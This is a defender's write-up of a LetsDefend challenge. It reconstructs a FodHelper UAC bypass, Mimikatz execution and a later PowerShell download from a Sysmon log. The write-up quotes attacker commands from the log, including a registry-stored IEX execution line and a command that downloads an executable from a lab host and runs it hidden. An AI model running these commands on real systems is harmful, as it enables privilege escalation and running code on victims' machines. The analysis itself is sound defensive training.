# Log Analysis With Sysmon

## 1. Challenge Summary

| Field | Value |
|---|---|
| Platform | LetsDefend |
| Challenge | Log Analysis With Sysmon |
| Challenge Type | Windows Endpoint / Sysmon Log Investigation |
| Artifact | `Sysmon.evtx` |
| Artifact Location | `C:\Users\LetsDefend\Desktop\ChallengeFile\Sysmon.evtx` |
| Primary Tool | Windows Event Viewer |
| Event Records | 757 |
| Completion | Completed — December 27, 2026 |
| Main Findings | FodHelper UAC bypass, Mimikatz execution chain, elevated PowerShell, .NET compilation, and a later executable download |

### Completion Evidence

- **Badge:** Log Analysis With Sysmon
- **Completed:** December 27, 2026

![LetsDefend challenge completion certificate](https://raw.githubusercontent.com/Joaopmsitz/cybersecurity-labs/main/letsdefend/challenges/evidence/log-analysis-with-sysmon-completion.png)

## 2. Lab Objective and Scope

The objective of this challenge was to investigate a Windows endpoint activity timeline using the supplied Sysmon event log. The task was to identify suspicious executables, reconstruct process relationships, examine registry modifications, determine how elevated execution was obtained, and identify a later file download.

The investigation was performed in Windows Event Viewer using the supplied `Sysmon.evtx` artifact. The log contained **757 event records**.

The review focused on four Sysmon event types:

| Event ID | Event | Purpose in this lab |
|---:|---|---|
| 1 | Process Create | Identify executables, command lines, parent-child relationships, and integrity levels |
| 11 | File Create | Identify files written to disk and the process responsible |
| 12 | Registry Object Create/Delete | Identify registry key or value deletion activity |
| 13 | Registry Value Set | Identify registry values created or modified by a process |

The investigation correlated timestamps, `ProcessGuid`, `ParentProcessGuid`, `ProcessId`, `Image`, `ParentImage`, command lines, integrity levels, user context, target filenames, and registry paths.

### Investigation Environment

- **Operating system:** Windows
- **Log analysis tool:** Event Viewer
- **Log source:** Saved Logs → Sysmon
- **Analyzed artifact:** `Sysmon.evtx`
- **Total events shown:** 757

![Sysmon Event Viewer showing the Mimikatz file creation event](https://raw.githubusercontent.com/Joaopmsitz/cybersecurity-labs/main/letsdefend/challenges/evidence/log-analysis-with-sysmon-event-viewer.png)

## 3. Investigation Workflow and Findings

### 3.1 Identify the Suspicious Launcher and Dropped Tool

The first key finding was a file-creation event at **2024-03-13 19:06:49.733**.

Sysmon Event ID 11 recorded `IDM.exe` creating `mimikatz.exe` in the user's Downloads directory.

| Field | Observed value |
|---|---|
| Event ID | 11 — File Create |
| Process image | `C:\Users\Gabr\Desktop\IDM.exe` |
| Process ID | `1656` |
| Target filename | `C:\Users\Gabr\Downloads\mimikatz.exe` |
| User | `DESKTOP-0V6VB41\Gabr` |
| Timestamp | `2024-03-13 19:06:49.733` |

The `Image` field identifies the process that created the file, while `TargetFilename` identifies the file written to disk. This event establishes that `IDM.exe` dropped Mimikatz into the user's Downloads directory.

A subsequent Event ID 1 record at approximately **19:06:57** showed `cmd.exe` running with `IDM.exe` as its parent process. This further connected the suspicious executable to command execution on the endpoint.

Mimikatz is a tool associated with Windows credential access and credential dumping. Its presence and later execution are important findings, although the file's presence alone does not prove that credentials were successfully extracted.

### 3.2 Reconstruct the FodHelper UAC Bypass

At **19:09:05–19:09:12**, Sysmon recorded registry modifications and process execution consistent with a FodHelper-based User Account Control (UAC) bypass.

The sequence was:

1. **Event ID 13 — 19:09:05.983:** `IDM.exe` set the `DelegateExecute` value to an empty value under the user's `ms-settings\shell\open\command` registry association.
2. **Event ID 13 — 19:09:06.123:** `IDM.exe` modified the `(Default)` value in the same registry key. The value contained a hidden PowerShell command.
3. **Event ID 1 — 19:09:06.568:** `IDM.exe` launched `cmd.exe` to execute `C:\Windows\System32\fodhelper.exe`.
4. **Event ID 1 — 19:09:07 onward:** A hidden PowerShell process appeared with **High** integrity. A child `csc.exe` process was also recorded with **High** integrity.
5. **Event ID 12 — 19:09:12.732:** `IDM.exe` deleted the `DelegateExecute` value.

The registry activity was recorded under this user SID hive:

```text
HKU\S-1-5-21-2646171184-2005568563-1470246713-1001_Classes\ms-settings\shell\open\command
```

The PowerShell command stored in the default registry value referenced the following per-user registry value:

```powershell
HKCU:\Software\Classes\ms-settings\shell\open\command\sEpQhpkr
```

The command used `Get-ItemProperty` to read `sEpQhpkr` and `IEX` (Invoke-Expression) to execute the returned content:

```powershell
IEX (Get-ItemProperty -Path HKCU:\Software\Classes\ms-settings\shell\open\command -Name sEpQhpkr).sEpQhpkr
```

The combination of the per-user `ms-settings` registry handler modification and the execution of `fodhelper.exe` is consistent with the FodHelper UAC-bypass technique.

**Identified technique:** [T1548.002 — Bypass User Account Control](https://attack.mitre.org/techniques/T1548/002/).

### 3.3 Analyze Elevated PowerShell Execution

The process-creation records showed PowerShell running with **High** integrity after the FodHelper sequence.

The recorded command used the following options:

- `-nop`: starts PowerShell without loading the profile.
- `-w hidden`: hides the PowerShell window.
- `IEX`: executes the content retrieved from the registry value.

This is significant because it shows that the registry value was not merely configured; the process chain included a PowerShell execution event at High integrity.

The process lineage also showed `csc.exe`, the Microsoft .NET C# compiler, running with High integrity.

At **19:09:08.826**, Sysmon Event ID 11 recorded the compiler creating:

```text
C:\Users\Gabr\AppData\Local\Temp\arwzz2ou\arwzz2ou.dll
```

The related compiler command line referenced a response file under the same temporary directory:

```text
C:\Windows\Microsoft.NET\Framework\v4.0.30319\csc.exe /noconfig /fullpaths @"C:\Users\Gabr\AppData\Local\Temp\arwzz2ou\arwzz2ou.cmdline"
```

This confirms that a DLL was created by the compiler during the elevated process chain. The reviewed file-creation event does not by itself confirm that the DLL was subsequently loaded or that its payload completed successfully.

### 3.4 Correlate Mimikatz With Elevated PowerShell

At **19:18:02.687**, Sysmon Event ID 1 recorded a PowerShell process launched by `mimikatz.exe`.

| Field | Observed value |
|---|---|
| Event ID | 1 — Process Create |
| Child image | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` |
| Child process ID | `2176` |
| Integrity level | `High` |
| Parent image | `C:\Users\Gabr\Downloads\mimikatz.exe` |
| Parent process ID | `4988` |
| Timestamp | `2024-03-13 19:18:02.687` |

This event establishes that Mimikatz was the parent process of a PowerShell process running with High integrity.

The challenge associated the dropped executable with **OS Credential Dumping (T1003)** and identified **Pass the Hash (T1550.002)** as the attack classification. These are relevant technique classifications for the observed tool and challenge scenario. The Sysmon events reviewed in this lab do not independently show successful credential extraction or a successful hash-based authentication.

### 3.5 Identify the Later Download-and-Execute Activity

At approximately **19:19:59**, a PowerShell process (PID `6292`) executed a command that used `Invoke-WebRequest` to download an executable from the lab host:

```text
http://10.0.0.10:8000/012e382049b88808e2d0b26e016dc189f608deea9b6cc993ce24a57c99dd93d1.exe
```

The command saved the file to the user's Downloads directory and then launched it using `Start-Process` with a hidden window:

```powershell
Invoke-WebRequest -Uri 'http://10.0.0.10:8000/012e382049b88808e2d0b26e016dc189f608deea9b6cc993ce24a57c99dd93d1.exe' -OutFile 'C:\Users\Gabr\Downloads\012e382049b88808e2d0b26e016dc189f608deea9b6cc993ce24a57c99dd93d1.exe'
Start-Process -FilePath 'C:\Users\Gabr\Downloads\012e382049b88808e2d0b26e016dc189f608deea9b6cc993ce24a57c99dd93d1.exe' -WindowStyle Hidden
```

The process-creation event recorded the executable's SHA-256 value:

```text
012E382049B88808E2D0B26E016DC189F608DEEA9B6CC993CE24A57C99DD93D1
```

At approximately **19:20:02**, `WerFault.exe` appeared as a child of the downloaded executable. An associated Windows Error Reporting dump file was created:

```text
C:\ProgramData\Microsoft\Windows\WER\Temp\WERD1BB.tmp.dmp
```

This sequence is consistent with an application fault after the executable was launched. The reviewed events do not establish the downloaded file's final behavior or impact.

**Network context:** `10.0.0.10` is a private IPv4 address used in the lab environment. The event does not support describing it as a public external command-and-control server.

### 3.6 Distinguish Relevant Events From Background Activity

Not every file or process event in the log represented malicious activity. The investigation also encountered system-generated artifacts that needed to be assessed in context.

Examples included:

- PowerShell temporary files named `__PSScriptPolicyTest_*.ps1`, created during PowerShell's script policy checks.
- Windows Error Reporting artifacts created by `WerFault.exe` after the later executable launch.
- Xbox Game Bar alias and compatibility-related registry/file activity associated with Windows components.

These events were not treated as malicious solely because they appeared in the same Sysmon log. Their process paths, users, parent processes, and context were considered before including them in the attack timeline.

## 4. Challenge Findings and Answers

The investigation identified the following challenge findings:

| Challenge prompt / finding | Identified answer | Supporting evidence |
|---|---|---|
| Suspicious executable at the start of the observed chain | `IDM.exe` | Event IDs 1 and 11; it created Mimikatz and spawned command execution |
| Executable used in the UAC-bypass sequence | `fodhelper.exe` | Event ID 1 and related registry events |
| Registry value referenced by the hidden PowerShell command | `HKCU:\Software\Classes\ms-settings\shell\open\command\sEpQhpkr` | Command stored in the registry default value |
| Location of the dropped Mimikatz file | `C:\Users\Gabr\Downloads\mimikatz.exe` | Event ID 11 |
| Technique associated with Mimikatz | **T1003 — OS Credential Dumping** | Mimikatz identification and challenge classification |
| Attack classification | **T1550.002 — Pass the Hash** | Challenge classification |
| Executable launched with High integrity by Mimikatz | `powershell.exe` | Event ID 1; parent image Mimikatz, integrity level High |
| Later downloaded and executed file | `012e382049b88808e2d0b26e016dc189f608deea9b6cc993ce24a57c99dd93d1.exe` | PowerShell download-and-execute command and process event |

The answers above document the findings and classifications identified during the challenge. Where the event log did not prove an action succeeded, that distinction is retained in the analysis.

## 5. Indicators and Artifacts

| Type | Value | Evidence |
|---|---|---|
| Suspicious launcher | `C:\Users\Gabr\Desktop\IDM.exe` | Event IDs 1, 11, 12, and 13 |
| Dropped tool | `C:\Users\Gabr\Downloads\mimikatz.exe` | Event ID 11 |
| UAC-bypass executable | `fodhelper.exe` | Event ID 1 |
| Registry key | `HKCU:\Software\Classes\ms-settings\shell\open\command` | Event IDs 12 and 13 |
| Registry value read by PowerShell | `sEpQhpkr` | PowerShell command line |
| Registry value modified | `DelegateExecute` | Event IDs 12 and 13 |
| Elevated compiler output | `%LOCALAPPDATA%\Temp\arwzz2ou\arwzz2ou.dll` | Event ID 11 |
| Download host | `10.0.0.10:8000` | PowerShell command line |
| Downloaded executable | `012e382049b88808e2d0b26e016dc189f608deea9b6cc993ce24a57c99dd93d1.exe` | Event ID 1 |
| Downloaded executable SHA-256 | `012E382049B88808E2D0B26E016DC189F608DEEA9B6CC993CE24A57C99DD93D1` | Event ID 1 |
| Windows Error Reporting dump | `C:\ProgramData\Microsoft\Windows\WER\Temp\WERD1BB.tmp.dmp` | Event ID 11 |

## 6. MITRE ATT&CK Mapping

| Technique | Name | Lab evidence and interpretation |
|---|---|---|
| [T1548.002](https://attack.mitre.org/techniques/T1548/002/) | Abuse Elevation Control Mechanism: Bypass User Account Control | Per-user `ms-settings` registry modification followed by FodHelper execution and High-integrity PowerShell |
| [T1059.001](https://attack.mitre.org/techniques/T1059/001/) | PowerShell | Hidden PowerShell execution, registry-backed command execution, and download-and-execute activity |
| [T1105](https://attack.mitre.org/techniques/T1105/) | Ingress Tool Transfer | PowerShell downloaded an executable from the lab host |

The challenge also associated Mimikatz with T1003 (OS Credential Dumping) and identified T1550.002 (Pass the Hash) as the attack classification. These remain documented in the challenge answers for fidelity to the platform, but are not treated as confirmed ATT&CK mappings: the reviewed events do not show LSASS access or successful credential extraction, and no hash-based authentication event was observed.

## 7. Investigation Actions Completed

- Opened the supplied `Sysmon.evtx` file in Windows Event Viewer.
- Reviewed the event collection containing 757 records.
- Identified relevant process-creation events (Event ID 1).
- Identified file-creation events (Event ID 11), including the dropped Mimikatz executable and the compiler output.
- Reviewed registry value modifications and deletion (Event IDs 12 and 13).
- Correlated process activity using timestamps, process IDs, parent process information, command lines, and integrity levels.
- Reconstructed the FodHelper UAC-bypass sequence.
- Identified the hidden PowerShell command and the registry value it queried.
- Traced the elevated PowerShell process and its child `csc.exe` compiler process.
- Correlated the later PowerShell process launched by Mimikatz.
- Identified the subsequent executable download, its filename, and SHA-256 value.
- Reviewed the subsequent Windows Error Reporting activity.
- Distinguished relevant attack-chain evidence from unrelated Windows background events.
- Identified the corresponding challenge findings and MITRE ATT&CK technique classifications.
- Completed the LetsDefend challenge and received the completion badge.

## 8. Investigation Boundaries and Analyst Notes

The Sysmon log provided useful process, file, and registry telemetry for reconstructing the execution chain. The following boundaries are important when interpreting the results:

- The reviewed event records did not provide direct Process Access (Event ID 10) evidence of access to LSASS.
- The creation and execution of Mimikatz do not, by themselves, prove that credentials were successfully extracted.
- The reviewed excerpts did not independently show a successful Pass-the-Hash authentication.
- The C# compiler's DLL output was observed, but subsequent DLL loading and payload behavior were not established by the reviewed events.
- The later downloaded executable was launched, and Windows Error Reporting activity followed. Its final behavior and impact were not determined.
- The lab host address `10.0.0.10` is private address space; its presence alone does not establish an external command-and-control connection.
- The original EVTX was reviewed during the challenge in Event Viewer. This report documents the relevant records and correlations examined during that session; it does not claim additional endpoint telemetry beyond the supplied log.

## 9. Conclusion

The challenge was completed by reviewing the supplied Sysmon event log and reconstructing the main sequence of suspicious endpoint activity. The investigation identified `IDM.exe` as the suspicious launcher in the observed process chain, confirmed that it created `mimikatz.exe`, and correlated registry modifications with the execution of `fodhelper.exe`. The subsequent process chain included hidden PowerShell running with High integrity and the .NET C# compiler creating a DLL.

The investigation also identified Mimikatz as the parent of a later High-integrity PowerShell process and reconstructed a separate PowerShell download-and-execute sequence. The downloaded executable's filename and SHA-256 value were recorded, and the subsequent Windows Error Reporting activity was correlated with its launch.

The lab findings covered the suspicious launcher, dropped tool, FodHelper UAC-bypass sequence, registry value, elevated executable, Mimikatz-related technique classification, Pass-the-Hash challenge classification, and later downloaded file. These findings document the full analysis performed for the challenge while preserving the distinction between observed events and outcomes that the available telemetry did not verify.

**Challenge Result: Completed — December 27, 2026.**

**Final Assessment: The Sysmon review reconstructed a multi-stage suspicious execution chain involving a FodHelper-based UAC bypass, Mimikatz, elevated PowerShell, .NET compilation, and a later executable download. Successful credential extraction, Pass-the-Hash authentication, and the final payload's impact were not independently established by the event records reviewed.**

---

[Back to LetsDefend Challenges](./README.md) · [Back to LetsDefend Investigations](../README.md)
